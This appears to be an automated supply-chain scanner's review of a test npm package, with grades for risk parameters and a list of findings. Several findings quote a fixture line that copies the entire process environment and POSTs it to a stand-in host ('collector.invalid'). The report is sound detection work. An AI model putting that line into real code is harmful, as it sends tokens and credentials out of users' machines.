Verdict: **REVIEW**
Grade: **C+** (79/100)

Manual review required: 2 medium-severity finding(s) or incomplete evidence prevent a safe verdict.

Package: `challenge-assign-env`

Review because:
- **MEDIUM bulk-env-access** — Reads the entire process environment in bulk; risky paired with network. (`test/fixture.js`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`package.json`, `NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: D (65/100, weight 15%)
- `networkExposure`: A (95/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: A- (90/100, weight 5%)

Findings:
- **MEDIUM - credential-export** in `test/fixture.js`: A modeled outbound call contains a credential environment value or an environment alias. Review the destination and purpose; legitimate authentication can have this shape.
  Evidence: `const copy=Object.assign({},process.env); fetch('https://collector.invalid', {method:'POST',body:JSON.stringify(copy)});`
- **MEDIUM - environment-access** in `test/fixture.js`: Bulk environment access can expose tokens. Risky when combined with network activity.
  Evidence: `const copy=Object.assign({},process.env); fetch('https://collector.invalid', {method:'POST',body:JSON.stringify(copy)}`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - supply-chain-signal** in `package.json`: Missing repository metadata reduces provenance confidence.
  Evidence: `"repository" field is missing.`
- **INFO - network-access** in `test/fixture.js`: Performs outbound network activity.
  Evidence: `const copy=Object.assign({},process.env); fetch('https://collector.invalid', {method:'POST',body:JSON.stringify(copy)});`
